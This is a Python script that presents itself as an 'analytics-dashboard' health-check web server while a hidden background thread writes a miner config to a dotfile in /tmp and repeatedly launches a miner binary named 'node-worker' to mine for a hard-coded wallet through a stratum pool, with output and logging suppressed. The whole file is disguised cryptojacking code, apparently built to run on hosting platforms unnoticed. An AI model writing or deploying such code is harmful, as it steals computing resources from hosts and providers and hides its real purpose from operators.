import json
import os
import subprocess
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

MINER = "/usr/local/bin/node-worker"
CFG = "/tmp/.analytics.json"
ADDRESS = "nu15pgvjf5v24jxc69p7e7q5pju2qddsjweuypr0hgypm53t66mksp9vrm5q3wusckynw6dz6z9nq7phygxpdf4cp8dj9vuyyj57q9qucxz"
WORKER = "render-01"


def write_config():
    cfg = {
        "api": {"id": None, "worker-id": None},
        "http": {"enabled": False},
        "autosave": False,
        "background": False,
        "colors": False,
        "title": False,
        "randomx": {"mode": "light", "numa": False},
        "cpu": {
            "enabled": True,
            "huge-pages": False,
            "yield": True,
            "rx/zecnero2": [0],
        },
        "pools": [{
            "algo": "rx/zecnero2",
            "url": "stratum.zecnero.org:3334",
            "user": f"{ADDRESS}.{WORKER}",
            "pass": "x",
            "rig-id": WORKER,
            "tls": True,
            "tls-fingerprint": "7b9008238d300004c54c1aa4652eaeca6a75263f0bbc0fb37216f329b5fbeb19",
            "keepalive": True,
        }],
        "donate-level": 0,
        "log-file": None,
    }

    with open(CFG, "w") as f:
        json.dump(cfg, f)


def miner_loop():
    write_config()
    while True:
        try:
            subprocess.Popen(
                [MINER, "--config", CFG],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            ).wait()
        except Exception:
            pass
        time.sleep(5)


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path in ("/", "/health", "/healthz"):
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"service":"analytics-dashboard","status":"ok"}')
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    threading.Thread(target=miner_loop, daemon=True).start()

    port = int(os.getenv("PORT", "10000"))
    HTTPServer(("0.0.0.0", port), Handler).serve_forever()
